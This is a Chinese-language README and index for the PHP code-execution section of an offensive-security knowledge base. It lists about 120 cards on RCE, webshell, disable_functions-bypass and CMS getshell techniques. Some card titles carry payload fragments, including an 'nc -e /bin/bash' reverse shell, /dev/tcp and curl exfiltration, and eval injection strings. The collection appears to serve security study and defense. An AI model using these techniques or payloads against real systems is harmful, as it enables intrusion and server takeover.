# PHP 代码执行

## 这层是什么

命令执行、代码执行、回调与绕过。

## 允许放入

- 一个具体场景/技巧的蒸馏卡片（原理、触发条件、利用步骤、PoC、检测与防御）
- 该层技术的总览、术语、前置知识、目录导航
- 经过核对的攻防思路与最小复现片段

## 不允许放入

- CVE 详情与版本清单（统一放 cve/）
- 安全资讯、招聘、活动、纯新闻
- 未提炼的原文转载、长段摘录
- 与主题无关的工具安装教程

## 子目录

- （暂无子目录；新增场景卡直接放在本目录）

## 场景索引

<!-- AUTO-INDEX:START -->
| 卡片 | 状态 | 置信度 | 更新时间 |
|---|---|---|---|
| [.htaccess AddHandler cgi-script 让上传脚本由 CGI 执行绕过 disable_functions](web-php-rce-htaccess-cgi-addhandler-bypass-disable-functions.md) | verified | high | 2026-11-05 |
| [.htaccess 借 mod_fcgid 的 FcgidWrapper 执行任意命令：Options +ExecCGI + AddHandler fcgid-script 映射扩展名，FcgidWrapper 指向 cmd/脚本](web-php-rce-htaccess-fcgidwrapper-command-execution.md) | verified | high | 2026-11-21 |
| [.htaccess 将 pcre.backtrack_limit 置 0 使 preg_match 返回 false 绕过正则黑名单](web-php-rce-htaccess-pcre-backtrack-limit-bypass.md) | verified | high | 2026-11-05 |
| [.htaccess 开启 SSI 后上传页面执行任意命令与读取文件](web-php-rce-htaccess-ssi-includes-exec.md) | verified | high | 2026-11-05 |
| [0o0o 嵌套混淆生成器：随机双字母表 strtr 前置密钥 + urldecode 字母表拼装变量函数，双层 eval 隐藏 sink 名](web-php-rce-webshell-0o0o-nested-obfuscator-random-alphabet.md) | verified | medium | 2026-11-08 |
| [17 字符 eval 限制下 usort(...$_GET) 展开：create_function 代码位注入执行任意 PHP](web-php-rce-eval-usort-spread-create-function-injection.md) | verified | medium | 2026-11-20 |
| [18 字节内、字母数字黑名单下的 PHP 短 webshell：`${高字节^0xff}{下标}()` 用 `${}` 可变变量 + `{}` 旧式下标直接调用函数](web-php-rce-no-alnum-variable-variable-xor-short-webshell.md) | verified | high | 2026-12-15 |
| [74CMS v5.0.1 后台 site_domain 配置注入：var_export+stripslashes 写 url.php，直接访问配置执行 getshell](web-php-rce-74cms-site-domain-config-var-export-injection.md) | verified | high | 2026-11-21 |
| [baigoSSO v3.0.1 后台基本设置：站点名称未转义直接拼进 opt_base.inc.php 的 define 单引号常量，闭合单引号注入 phpinfo/webshell](web-php-rce-baigosso-backend-site-name-config-const-injection.md) | verified | high | 2026-12-17 |
| [baijiacms file_save 图片压缩命令注入：URL 扩展名（含 ; 与 ${IFS}）拼进 system('convert ...') 执行任意命令（CNVD-2023-00008）](web-php-rce-baijiacms-filesave-extension-command-injection.md) | verified | high | 2026-11-14 |
| [baijiacms 微信授权文件上传文件名进 file_save 的 system('convert ...')：txt 后缀约束下用分号注入命令，cd .. 绕过斜杠限制](web-php-rce-baijiacms-weixin-upload-filename-command-injection.md) | verified | medium | 2026-11-16 |
| [Bludit CMS 后台插件 webhook 触发 downloadfiles/TCP::download：远程下载压缩包解压到 remote-content 目录写 webshell](web-php-bludit-plugin-webhook-downloadfiles-unzip-webshell.md) | verified | medium | 2026-11-17 |
| [BlueCMS 后台模板编辑 tpl_name 相对路径穿越：加载并覆盖站点根 .php 文件插入 eval 后门](web-php-rce-bluecms-tpl-manage-tpl-name-traversal-write.md) | verified | medium | 2026-12-12 |
| [Cacti 1.1.27 CVE-2017-16641：后台把 RRDtool Binary Path 设为 nc -e /bin/bash IP PORT #，settings.php 原样存 path_rrdtool，rrd_init() 拼入 popen 且 poller.php 周期调用 → 命令执行](web-php-rce-cacti-cve-2017-16641-path-rrdtool-popen-command-injection.md) | verified | high | 2026-12-22 |
| [Cacti 1.1.27 CVE-2017-16660：改 Cacti Log Path 指向可访问 PHP 文件，未授权请求 remote_agent.php 经 Client-ip 头把 PHP 代码带进 cacti_log() 追加写日志 → 日志投毒 RCE](web-php-rce-cacti-cve-2017-16660-path-cactilog-remote-agent-client-ip-log-poisoning.md) | verified | high | 2026-12-22 |
| [Cacti ≤1.2.28 认证后命令注入：图形模板 RRDTool 参数未过滤写 PHP 文件 RCE（CVE-2025-24367）](web-php-rce-cacti-cve-2025-24367-rrdtool-parameter-injection.md) | verified | medium | 2026-11-05 |
| [cat 被过滤或不可用时的替代文件读取命令矩阵：tac/head/tail/rev/od/vim/man/dd 与 date/点号报错读取](web-php-rce-alternate-file-read-commands-error-oracle.md) | verified | high | 2026-11-14 |
| [CatfishCMS 删 application/install.lock 与 .htaccess 后重装：安装向导数据库名 `',eval($_GET[1]),'` 闭引号写入 application/database.php，访问 ?1=phpinfo(); 触发 RCE](web-php-catfishcms-reinstall-database-name-eval-database-php-injection.md) | verified | high | 2026-12-16 |
| [Chamilo LMS bigupload 未授权上传 PHP 文件致 RCE（CVE-2023-4220）：action=post-unsupported 直接落地 files/ 目录](web-php-rce-chamilo-bigupload-post-unsupported-php-upload-rce.md) | verified | medium | 2026-11-07 |
| [class_exists+new $classname($p1,$p2) 实例化任意 PHP 内置类：GlobIterator 列目录、SimpleXMLElement 走 php://filter XXE 读文件](web-php-rce-class-exists-new-classname-builtin-instantiation.md) | verified | high | 2026-12-13 |
| [CMS 后台静态页生成设置改「自定义静态页面存储主路径」为 1.asp + 文章正文放木马 → 重新生成静态页面即写 ASP WebShell（后台弱口令 → 任意后缀静态文件生成）](web-php-rce-cms-admin-static-page-storage-path-asp-webshell.md) | verified | low | 2026-12-22 |
| [CMS 源码内置 copy 后门：session 参数 md5 门禁 + url=php://input 把 POST 体写入任意文件](web-php-rce-md5-gated-copy-php-input-backdoor.md) | verified | high | 2026-11-16 |
| [CmsEasy 5.5 表单字段默认值取自请求参数，getform 用 preg_replace /e 将 {?代码} 拼进 eval('return …') 执行](web-php-rce-cmseasy-getform-template-placeholder-eval.md) | verified | high | 2026-12-13 |
| [CmsEasy 7.7 后台第三方代码 header/footer 写入 header-js.html 被模板包含导致 RCE（CNVD-2024-10069）](web-php-rce-cmseasy-thirdparty-header-footer-write-php.md) | verified | high | 2026-11-09 |
| [CmsEasy 7.7.4 后台自定义表配置 serialize(POST) 写入 category_<id>.php：只过滤值不过滤参数名，参数名注入 PHP 代码 Getshell](web-php-rce-cmseasy-table-tagconfig-serialize-param-name-injection.md) | verified | high | 2026-11-16 |
| [CmsEasy 7.7.5 后台模板保存路径穿越写 WebShell（CVE-2021-42643）](web-php-rce-cmseasy-cve-2021-42643-template-save-file-write.md) | verified | medium | 2026-11-06 |
| [CmsEasy 后台 update_admin downfile_action 任意 URL 下载压缩包并解压：升级包内文件落 Web 目录写 WebShell](web-php-rce-cmseasy-update-admin-downfile-unzip-webshell.md) | verified | medium | 2026-11-17 |
| [CmsEasy 后台语言包 add_action 把键值插入语言 PHP 数组：破坏字符串与数组语法注入代码 RCE](web-php-rce-cmseasy-language-admin-add-action-array-injection.md) | verified | low | 2026-11-17 |
| [CodeFever 邮箱验证码接口命令注入：邮箱参数过正则后拼进 Mail::send 的 exec 实现 RCE（CVE-2023-26817）](web-php-rce-codefever-email-command-injection.md) | verified | medium | 2026-11-11 |
| [Codiad 文件管理器搜索 path 参数只按路径过滤、未按 shell 参数严格转义：反引号命令替换盲注，回环 ping+tcpdump 验证后 /dev/tcp 反弹 shell](web-php-rce-codiad-filemanager-search-path-param-command-injection.md) | verified | high | 2026-12-22 |
| [count_chars 字符种类数 ≤13 + eval 黑名单下的 PHP 异或 webshell：!!a 布尔算术造数字、trim 整数转串、共享字母 XOR 压缩字符集，含多级异或/高字节异或/取反变体](web-php-rce-count-chars-distinct-char-limit-xor-minimal-alphabet-payload.md) | verified | high | 2026-12-15 |
| [CSCMS 4.2 后台插件 setting_save 经 _route_file/write_file 写 rewrite.php：note 换行跳出注释注入代码，动态函数 $_POST[0]($_POST[1]) 绕过转义 RCE](web-php-rce-cscms-plugins-setting-save-rewrite-file-write.md) | verified | high | 2026-11-16 |
| [CVE-2012-1823 PHP-CGI 参数注入 RCE：query string 被当作 php-cgi 选项，-d allow_url_include + auto_prepend_file=php://input 执行 POST 代码](web-php-rce-cve-2012-1823-php-cgi-querystring-argument-injection.md) | verified | high | 2026-11-08 |
| [CVE-2019-11043：Nginx 正则被 %0A 破坏致 PATH_INFO 为空，PHP-FPM path_info 指针前移改写 fcgi hash 注入 PHP_VALUE auto_prepend_file 实现 RCE](web-php-rce-cve-2019-11043-phpfpm-pathinfo-underflow-phpvalue-prepend.md) | verified | high | 2026-12-14 |
| [CVE-2021-32682 elFinder ≤2.1.58 archive name 参数注入：借 zip -T/-TT 选项执行命令](web-php-rce-elfinder-cve-2021-32682-archive-name-zip-tt-command.md) | verified | high | 2026-11-16 |
| [CVE-2023-36845 Juniper J-Web PHPRC 环境变量注入 RCE：query 的 PHPRC 指向 /dev/fd/0，POST body 当 php.ini 经 data:// 预包含执行 PHP](web-php-rce-juniper-jweb-phprc-env-injection-cve-2023-36845.md) | verified | high | 2026-11-13 |
| [CVE-2024-4577 PHP-CGI Windows Best-Fit 参数注入 RCE：0xAD 还原为 -d，allow_url_include + auto_prepend_file=php://input 执行 POST 代码](web-php-rce-cve-2024-4577-php-cgi-bestfit-argument-injection.md) | verified | high | 2026-11-08 |
| [DedeCMS 5.8.1 beta1 plus/flink.php Referer 注入 ShowMsg 模板：DedeTemplate 缓存 include + 双引号函数名绕过 CheckDisabledFunctions 前台 RCE](web-php-rce-dedecms-581-flink-showmsg-referer-ssti-doublequote-bypass.md) | verified | high | 2026-11-16 |
| [DedeCMS CVE-2022-36216：会员提升 id 参数经 addslashes+json_encode 反斜杠逃逸单引号，注入 password.data.php 代码执行](web-php-rce-dedecms-cve-2022-36216-member-toadmin-json-escape.md) | verified | high | 2026-11-14 |
| [DedeCMS V5.7 SP2 后台广告管理 getshell：ad_add.php 仅 addslashes 把 normbody[htmlcode] 存入 dede_myad → plus/ad_js.php 将 normbody 写入 data/cache/myad-<aid>.htm 后 include，广告代码填 --><?php ...?><!-- 即执行](web-php-rce-dedecms-ad-js-myad-cache-htm-include.md) | verified | high | 2026-12-21 |
| [DedeCMS V5.7 SP2 后台模板标签保存写文件 RCE：登录后台（弱口令）后从 tpl.php?action=upload 页取 token，再请求 tpl.php?filename=x.lib.php&action=savetagfile&content=<?php ... ?>&token=... 写入 include/taglib/x.lib.php，访问即执行](web-php-rce-dedecms-tpl-savetagfile-write-taglib-php.md) | verified | medium | 2026-12-20 |
| [DedeCMS V5.7 后台 tag_test_action.php 模板测试注入：token 空串绕过 csrf_check + partcode 传 runphp='yes' 模板标签直接 eval（CVE-2018-7700）](web-php-rce-dedecms-tag-test-action-csrf-token-empty-runphp-rce.md) | verified | high | 2026-12-21 |
| [DedeCMS V6.0.3 后台 article_template_rand/article_string_mix：请求参数直写 data/*.php 数据文件导致代码执行](web-php-rce-dedecms-v6-template-rand-string-mix-param-file-write.md) | verified | high | 2026-11-16 |
| [DedeCMS V6.0.3 后台栏目名/自由列表字段未过滤：生成的 .php 静态页写入恶意 PHP 代码](web-php-rce-dedecms-v6-column-freelist-field-php-page.md) | verified | medium | 2026-11-16 |
| [DedeCMS ≤5.7.113 后台 makehtml_homepage.php：position 路径穿越 + 模板内容回写覆盖 tags.php getshell](web-php-rce-dedecms-makehtml-homepage-position-file-write.md) | verified | high | 2026-11-08 |
| [DedeCMS ≤5.7.115 二阶任意文件覆盖：makehtml_homepage 写 homepageset 表 + task_do.php makeindex 触发 getshell](web-php-rce-dedecms-homepageset-task-do-stored-file-write.md) | verified | high | 2026-11-08 |
| [DeDeCMS 会员模型字段名/字段串二阶标签注入：runphp=yes 触发模板引擎 eval（CNVD-2025-20330）](web-php-rce-dedecms-field-tag-runphp-stored-injection.md) | verified | high | 2026-11-05 |
| [DedeCMS 后台 sys_verifies.php?action=getfiles 把 refiles 写进 modifytmp.inc：substr 去前三字符 + addslashes 绕过闭合引号注入 PHP（CVE-2018-9175）](web-php-rce-dedecms-sys-verifies-getfiles-refiles-write.md) | verified | high | 2026-11-17 |
| [DedeCMS 后台单页文档 filename 不校验扩展名：模板编译写入 .php + tpl.php 十六进制/拼接绕过恶意代码过滤](web-php-rce-dedecms-single-page-filename-php-template-compile.md) | verified | high | 2026-11-13 |
| [DedeCMS 后台字符串混淆页禁用函数/超全局变量过滤绕过：异或构造 _GET 变量名，用可变变量下标从 URL 取函数名与参数调用任意函数写 WebShell](web-php-rce-dedecms-stringmix-xor-get-variable-function-bypass.md) | verified | high | 2026-12-10 |
| [DedeCMS 后台文件管理器恶意代码过滤绕过：require_once 后缀逃出函数名黑名单，apache_request_headers+end 取请求头 data:// 负载执行 PHP](web-php-rce-dedecms-filemanage-apache-request-headers-require-once-data.md) | verified | high | 2026-12-13 |
| [DedeCMS 后台模板编辑 runphp 代码执行：index.htm 写入 {dede:field runphp=yes}@eval + 清空 cfg_disable_funs 后首页即 Webshell](web-php-rce-dedecms-backend-template-runphp-eval-webshell.md) | verified | high | 2026-11-16 |
| [DedeCMS 文件管理编辑绕过扩展名黑名单写 .htm 模板：模板 include 执行 PHP，配合存储型 XSS 借管理员会话 getshell](web-php-rce-dedecms-filemanage-htm-extension-blacklist-template-include.md) | verified | high | 2026-11-13 |
| [DedeCMS 超级管理员模板标签源码编辑 getshell：substr_replace 动态构造 system 绕过恶意代码检测](web-php-rce-dedecms-template-tag-source-substr-replace-waf-bypass.md) | verified | medium | 2026-11-06 |
| [disable_functions 绕过完整链路：FastCGI PHP_ADMIN_VALUE extension 加载内嵌命令的任意扩展 → 起 php -n -S 无 php.ini 的内置服务器 → .antproxy.php 代理执行命令](web-php-rce-fastcgi-extension-arbitrary-ext-php-n-server-antproxy.md) | verified | medium | 2026-12-15 |
| [disable_functions 绕过：PHP 中用未禁用的 stream_socket_client 直连本机 php-fpm unix socket，FastCGI PHP_VALUE auto_prepend_file=php://input 执行代码](web-php-rce-disable-functions-stream-socket-client-php-fpm-unix-socket-fastcgi.md) | verified | high | 2026-12-16 |
| [Discuz 任意文件删除删 data/install.lock 后重装：数据表前缀注入 config_ucenter.php 写 webshell](web-php-rce-discuz-install-lock-reinstall-tablepre-config-injection.md) | verified | medium | 2026-12-14 |
| [Discuz! 6.x/7.x request_order=GP 绕过 GLOBALS 防护：Cookie 覆盖 $GLOBALS 后 _DCACHE smilies 搜索数组带 /e 修饰符执行 phpinfo](web-php-rce-discuz-globals-cookie-overwrite-preg-replace-e.md) | verified | high | 2026-12-14 |
| [Discuz! X output_replace 的 $_G['setting']['output']['preg'] 搜索/替换数组可控导致代码执行：Memcached 未授权访问 set 覆盖 <前缀>_setting 缓存写入序列化设置，访问 forum.php?mod=ajax&inajax=yes&action=getthreadtypes 触发（老版 preg_replace /e、X3.4 preg_replace_callback+create_function）写 webshell](web-php-rce-discuz-output-replace-setting-memcached-preg-replace-e-create-function.md) | verified | high | 2026-12-21 |
| [Discuz!ML V3.x 语言 Cookie 代码注入：language 未过滤进入 DISCUZ_LANG → template() 模板缓存文件名可控 → include 执行注入 PHP](web-php-rce-discuzml-language-cookie-template-cache-code-injection.md) | verified | high | 2026-12-15 |
| [DouPHP 1.5 删 install.lock 重装 + 数据库主机字段注入 ${file_put_contents(...)}：config.php 双引号二次解析写 WebShell](web-php-rce-douphp-config-reinstall-file-put-contents.md) | verified | high | 2026-11-17 |
| [Drupal 7 CVE-2018-7600 表单渲染数组注入变体：注入 name[#attached][assert][] 走 drupal_process_attached 的 call_user_func_array($callback,$args) 以可控参数调 assert 执行任意 PHP 代码（命令函数被 disable_functions 禁用时仍可用）](web-php-rce-drupal7-cve-2018-7600-attached-call-user-func-array-assert-rce.md) | verified | high | 2026-12-20 |
| [Drupal 8 CVE-2018-7600 表单渲染数组注入 RCE（Drupalgeddon2）](web-php-rce-drupal-cve-2018-7600-drupalgeddon2.md) | verified | high | 2026-11-07 |
| [DuomiCMS 3.0 前台 search.php searchword 注入模板 {if:} 标签：{duomicms:searchword} 占位符替换后进 parseIf，条件表达式被拼进 @eval("if(...)") 执行 PHP](web-php-rce-duomicms-searchword-parseif-iflabel-eval.md) | verified | high | 2026-12-20 |
| [ECShop 前台 insert_ads Referer 注入 getshell：union select 伪造 position_id 与 position_style，模板 {$...} 经 preg_replace /e 的 select() 单引号逃逸 assert 写 webshell（3.x 拆 union/select 绕 safety.php，RCE 限 PHP < 5.3.0）](web-php-rce-ecshop-referer-insert-ads-position-style-preg-replace-e-getshell.md) | verified | high | 2026-12-20 |
| [elFinder ≤2.1.47 PHP connector：上传文件夹带 shell 元字符，rotate 触发 imgRotate 里 $path 未加引号造成命令注入（CVE-2019-9194）](web-php-rce-elfinder-imgrotate-filename-command-injection.md) | verified | high | 2026-11-09 |
| [EmpireBak v5.1 数据库备份 tablename 注入 config.php 写马](web-php-rce-empirebak-backup-tablename-config-injection.md) | verified | high | 2026-11-12 |
| [EmpireCMS 源码泄露到 getshell：从 phome_enewsuser 提取管理员 MD5+盐登录后台，再用内置 Ebak 备份 tablename 注入写 config.php](web-php-rce-empirecms-source-leak-enewsuser-ebak-getshell.md) | verified | high | 2026-11-16 |
| [escapeshellcmd 之下仍能执行：黑名单只封读文件命令（cat/tac/nl/head/tail/read）而漏掉 env，两段 md5（松散 0e/数组 + 严格数组）过关后直接读环境变量拿 flag](web-php-rce-escapeshellcmd-blacklist-env-flag-read.md) | verified | high | 2026-11-08 |
| [eval 前的字符集排列校验被「少一个字母」绕过：用剩余标识符拼出变量函数调用执行 POST 参数](ctf-web-eval-char-permutation-post-param-rce.md) | verified | medium | 2026-11-09 |
| [eval 无字母数字 + strlen≤40/50：用 { 与控制字节异或拼出 getFlag 并变量函数调用（28 字节）；下划线也被滤时改用中文或 %7f–%8c 高字节变量名](web-php-rce-eval-no-alnum-brace-xor-getflag-length-limit.md) | verified | high | 2026-12-20 |
| [eval 无字母数字极限绕过（无需上传）：短标签 <?= 配反引号与 shell glob，???/??? 展开为 /bin/cat、%20 代空格、/???/???/????/* 通配目录读源码/flag（≤35 字符）](web-php-rce-eval-no-alnum-shorttag-backtick-glob-cat-read-file.md) | verified | medium | 2026-12-20 |
| [eval 无字母数字绕过：短标签 + 反引号 source glob 匹配上传临时文件执行命令](web-php-rce-eval-no-alnum-shorttag-backtick-glob-tmp-upload.md) | verified | medium | 2026-11-17 |
| [eval 正则函数调用检测：函数名加引号绕过 + ThinkPHP input() 两级取值构造 system(/readflag)](web-php-rce-eval-quoted-function-input-helper-waf-bypass.md) | verified | medium | 2026-11-08 |
| [eval 禁引号/方括号字符黑名单下，用 base_convert 36 进制与 chr 构造函数名和路径调用 scandir/readfile](web-php-rce-eval-char-blacklist-base-convert-chr-construction.md) | verified | high | 2026-12-14 |
| [eval 长度上限 17 的超短 trampoline：反引号/exec/include 把命令与代码源外置到 $_GET](web-php-rce-eval-length-limit-superglobal-trampoline.md) | verified | medium | 2026-11-20 |
| [eval(hex2bin(session_id(session_start())))：PHPSESSID 放十六进制串解码成任意 PHP 代码，绕过会话 ID 字符集限制](web-php-rce-hex2bin-session-id-code.md) | verified | high | 2026-11-16 |
| [eval(var_dump($input)) 注入：用 $_GET[1]($_GET[2]) 变量函数绕过关键词过滤执行命令](web-php-rce-eval-var-dump-superglobal-variable-function.md) | verified | medium | 2026-11-06 |
| [exec 无回显 RCE 用 curl --data "$(命令)" 外带执行结果](web-php-rce-exec-silent-curl-oob-exfil.md) | verified | high | 2026-11-08 |
| [extract($_POST) + 校验函数 goAway() 未 exit：assert("(int)$pi == 3") 字符串仍在执行，pi=phpinfo() 直接忽略校验执行代码](web-php-rce-extract-assert-missing-exit.md) | verified | high | 2026-12-13 |
| [Fastadmin 后台权限规则条件代码注入：裸 PHP 函数 + 二级管理员登录触发 + 远程下载/Base64 分步写 WebShell](web-php-rce-fastadmin-auth-rule-condition-code-injection-webshell.md) | verified | high | 2026-11-07 |
| [file_put_contents 死亡前缀的替代过滤器矩阵：base64 受限时用 rot13、strip_tags 组合、zlib 组合、.htaccess 预包含与 iconv 编码绕过](web-php-rce-put-contents-exit-prefix-filter-matrix-alternatives.md) | verified | medium | 2026-11-21 |
| [Flarum 后台自定义 CSS 写入 Phar 载荷并 data-uri(phar://) 触发反序列化：phpggc tar 格式 Monolog/RCE6 反弹 Shell（1.6.0 实测）](web-php-rce-flarum-custom-css-phar-monolog-rce.md) | verified | high | 2026-11-12 |
| [FlexPaper 2.3.6 未授权任意文件删除清空配置触发重装：setup.php 的 PDF2SWF_PATH/PDF2JSON_PATH GET 参数直入 exec 造成命令注入 RCE](web-php-flexpaper-change-config-delete-reinstall-setup-exec-rce.md) | verified | medium | 2026-12-14 |
| [foreach($input as $k=>$v) $this->$k=$v++ 覆盖对象任意属性（含 private），__destruct 把 get_object_vars 用 var_export 写进固定目录+可控文件名](web-php-rce-property-overwrite-destruct-var-export-file-write.md) | verified | medium | 2026-12-13 |
| [FoxCMS 后台 Sitemap 设置值未转义写入 config/cfg/sitemap.php：单引号闭合注入 system()，include 配置时 RCE（CVE-2025-25789）](web-php-rce-foxcms-sitemap-config-write-include-rce.md) | verified | high | 2026-12-10 |
| [FoxCMS 模板标签 id 参数拼接进编译模板导致 PHP 代码执行](web-php-rce-foxcms-taglib-id-code-injection.md) | verified | high | 2026-11-05 |
| [FrankenPHP php_ini 运行时注入：POST /config/apps/frankenphp/php_ini 清空 disable_functions/open_basedir](web-php-rce-frankenphp-php-ini-disable-functions-bypass.md) | verified | high | 2026-11-06 |
| [FreePBX CVE-2025-57819：认证绕过 + SQL 注入写 Webshell 到 RCE](web-php-rce-freepbx-cve-2025-57819-auth-bypass-sqli-webshell.md) | verified | high | 2026-11-05 |
| [FrPHP CMS 前台 customurl 报错注入改写数据库上传白名单：清 webconfig 缓存后上传 PHP getshell](web-php-rce-frphp-cms-sqli-upload-whitelist-cache-php.md) | verified | high | 2026-12-13 |
| [general_log 写马被 360webscan 拦截后用 <script language="php"> 标签与关键字字符串拼接绕过](web-php-rce-general-log-script-language-tag-concat-waf-bypass.md) | verified | high | 2026-11-18 |
| [general_log 写马被 WAF 拦截后用 <?php // + %0A 换行拆分代码绕过](web-php-rce-general-log-comment-newline-waf-bypass.md) | verified | medium | 2026-11-21 |
| [GIF 图片尾部追加 PHP 代码 + substr(原文件长度) 偏移跳过图片：eval(trim(substr(file_get_contents(".../k.gif"), 293930))) 远程图片马，绕 OpenRASP WEBDIR+ 等检测](web-php-rce-webshell-gif-tail-append-substr-offset-remote-load.md) | verified | medium | 2026-12-17 |
| [GLPI 0.85-9.4.5 备份 fichier 任意文件名 + GZIP 尾部 CRC 伪造：注释包裹二进制拼出 <?= 短标签写 webshell（CVE-2020-11060）](web-php-rce-glpi-backup-fichier-gzip-crc-webshell.md) | verified | high | 2026-11-18 |
| [GLPI 0.85-9.4.5 备份把可控 comment 经 gzip 落成 .php：爆破 DEFLATE 动态块内嵌 <?=/* 与存储块明文 webshell 的 PHP-gzip 多语言文件（CVE-2020-11060）](web-php-rce-glpi-backup-comment-gzip-deflate-block-polyglot-webshell.md) | verified | high | 2026-12-09 |
| [GreenCMS elFinder fileconnect 命令滥用：upload/mkfile/put 写 WebShell（CVE-2025-9415）](web-php-rce-greencms-elfinder-fileconnect-upload-put-webshell.md) | verified | medium | 2026-11-06 |
| [H3C 网管 portal_auth.mds 的 exec 拼接命令执行：config_reset 路由 type 进入 rm、local_submit 路由 suffix 进入 checkFileSize 的 mv/rm，backupAuthFile 的 cp 同源](web-php-rce-h3c-mds-portal-auth-exec-type-suffix-injection.md) | verified | medium | 2026-11-11 |
| [HkCms 后台模板编辑 PHP 短标签绕过语法黑名单：写入 <?= 代码触发模板重编译执行](web-php-rce-hkcms-template-edit-short-tag-recompile.md) | verified | high | 2026-12-11 |
| [HongCMS 3.0.0 后台模板保存 file 参数路径穿越：is_writable 限制下覆盖已存在 PHP 文件（models/user.php）写一句话 getshell](web-php-rce-hongcms-template-save-file-traversal-overwrite.md) | verified | high | 2026-12-18 |
| [Host 头控制 SERVER_NAME 拼出 php://filter 前缀：log 参数以 write=convert.base64-decode 解码写 webshell，`/.` 绕过 pathinfo 后缀检查](web-php-rce-server-name-host-prefix-filter-base64-write-webshell.md) | verified | high | 2026-12-14 |
| [Hsycms 安装向导写配置 getshell：write_config 用 str_replace 写 database.php，数据库名闭合引号直写 @eval；表前缀注入须先让 register_administrator 的 update 语句合法执行](web-php-rce-hsycms-install-write-config-dbname-prefix-injection.md) | verified | high | 2026-12-15 |
| [HYBBS 后台插件/模板名称未过滤写入 conf.php：name 参数闭合单引号注入 PHP 代码执行](web-php-rce-hybbs-plugin-template-name-code-injection-conf-php.md) | verified | high | 2026-11-17 |
| [HYBBS 后台插件删除 deldir 目录穿越：name=../Conf 递归删除 config.php，重装安装器可再注入配置](web-php-rce-hybbs-plugin-del-deldir-traversal-conf-delete-reinstall.md) | verified | medium | 2026-11-17 |
| [HYBBS 后台模板/插件 ZIP 上传只校验扩展名，解压到 View/Plugin 目录落 PHP webshell](web-php-rce-hybbs-admin-template-plugin-zip-upload-unzip-webshell.md) | verified | high | 2026-11-17 |
| [IBOS 后台数据库备份 shell 模式：备份文件名过滤不全拼接 mysqldump 命令注入 RCE](web-php-rce-ibos-database-backup-filename-command-injection.md) | verified | medium | 2026-11-13 |
| [iconv 被禁用时的 GCONV_PATH 绕过：用 iconv_strlen 或 php://filter convert.iconv 触发 gconv 模块加载 RCE](web-php-rce-iconv-strlen-filter-convert-gconv-bypass.md) | verified | high | 2026-11-18 |
| [ICPAS php/ping.php 将 ip/times 拼入 exec 执行 ping：jsondata[ip] 分号/管道命令注入](web-php-rce-icpas-ping-ip-exec-command-injection.md) | verified | medium | 2026-11-07 |
| [Image Uploader for CKEditor 后台 newpath 写插件配置：双引号 ${} 嵌套插值注入 getshell（CVE-2019-19502）](web-php-rce-imageuploader-pluginconfig-newpath-interpolation-getshell.md) | verified | high | 2026-11-18 |
| [ImageMagick CVE-2016-3714（ImageTragick）：MVG fill url() 命令注入，Imagick 处理恶意图片绕过 disable_functions](web-php-rce-imagemagick-cve-2016-3714-mvg-command-injection.md) | verified | high | 2026-11-17 |
| [Imagick 任意对象实例化借 vid:msl:/tmp/php* 通配上传临时文件执行 MSL：inline data 图像附带 PHP 代码经 write 落 webshell](web-php-rce-imagick-vid-msl-upload-temp-file-webshell.md) | verified | high | 2026-12-13 |
| [IP-guard WebServer flexpaper view.php 命令注入 RCE：doc/page 参数拼接进 tool_transform 的 exec，管道符执行 php.exe 写 webshell](web-php-rce-ipguard-flexpaper-view-php-command-injection.md) | verified | high | 2026-11-09 |
| [Joomla 后台 com_templates 模板编辑新建 cmd.php 写 WebShell RCE](web-php-rce-joomla-admin-template-editor-webshell.md) | verified | high | 2026-11-06 |
| [Joomla 后台扩展安装篡改语言包 ZIP：administrator/language/<tag>/ 下植入 PHP 后访问执行 WebShell（4.2.7 实测）](web-php-rce-joomla-language-pack-zip-webshell.md) | verified | high | 2026-11-12 |
| [KiteCMS 后台模板编辑 fileEdit 的 path 穿越：任意文件写入（可覆盖 WebShell）与任意文件读取](web-php-rce-kitecms-template-fileedit-path-traversal-write-read.md) | verified | high | 2026-11-13 |
| [KiteCMS 后台配置把上传后缀白名单写入数据库，任意上传点放行 PHP 文件 RCE](web-php-rce-kitecms-admin-upload-ext-config-database-php-upload.md) | verified | high | 2026-11-13 |
| [LifterLMS export_admin_table 用未校验 filename 拼 LLMS_TMP_DIR 且导出内容可控：学生资料写入 .php 导出文件后访问即执行（CVE-2020-6008）](web-php-rce-lifterlms-export-filename-php-write.md) | verified | medium | 2026-12-13 |
| [LimeSurvey 后台插件安装上传 ZIP 插件落地 PHP webshell：管理员凭据到手后的 RCE](web-php-rce-limesurvey-admin-plugin-install-webshell.md) | verified | high | 2026-12-13 |
| [Linux 命令注入黑名单绕过的命令名等价改写：拼接/引号/反斜杠/位置参数/编码/通配符/替代命令](web-php-rce-command-name-blacklist-equivalent-rewrites.md) | verified | high | 2026-11-11 |
| [lmxcms 后台执行 SQL 写采集规则 array 字段：采集测试 formatData 中 eval 拼接数据库字段导致代码执行](web-php-rce-lmxcms-sqlset-collect-array-eval.md) | verified | high | 2026-12-11 |
| [lmxcms 后台模板编辑 dir 路径穿越：file_put_contents 任意文件写入/新建 WebShell 与任意文件读取](web-php-rce-lmxcms-template-edit-dir-traversal-file-write.md) | verified | high | 2026-11-15 |
| [LotusCMS 3.0 page 参数 eval 注入 RCE：MSF exploit/multi/http/lcms_php_exec 自动探测 /cms/index.php?page=index 后投递 stage 拿 meterpreter](web-php-rce-lotuscms-3-page-param-eval-msf-lcms-php-exec.md) | verified | medium | 2026-12-18 |
| [Mallbuilder 后台 module_translations.php mod 参数 eval 注入命令执行：strtoupper 约束下 system/file_put_contents 写马](web-php-rce-mallbuilder-module-translations-eval-mod-injection.md) | verified | high | 2026-12-14 |
| [MantisBT 管理员配置注入 RCE：adm_config_set 写入 dot_tool，workflow_graph_img.php 拼入 Graphviz proc_open 执行命令](web-php-rce-mantisbt-admconfig-dot-tool-graphviz-command-injection.md) | verified | high | 2026-11-15 |
| [MetInfo 6.2.0 输出缓冲 __destruct 写文件 getshell：uploadify 报错回显可控 filename，SQLi 取配置后写入 1.php](web-php-rce-metinfo-ob-destruct-controlled-echo-file-write-webshell.md) | verified | high | 2026-12-14 |
| [MetInfo 删 config/install.lock 重装：安装向导数据库名填 met#*/@eval($_GET[1]);/* 写入 config_db.php，访问 ?1=system(...) 执行命令](web-php-rce-metinfo-reinstall-dbname-config-db-eval.md) | verified | medium | 2026-12-21 |
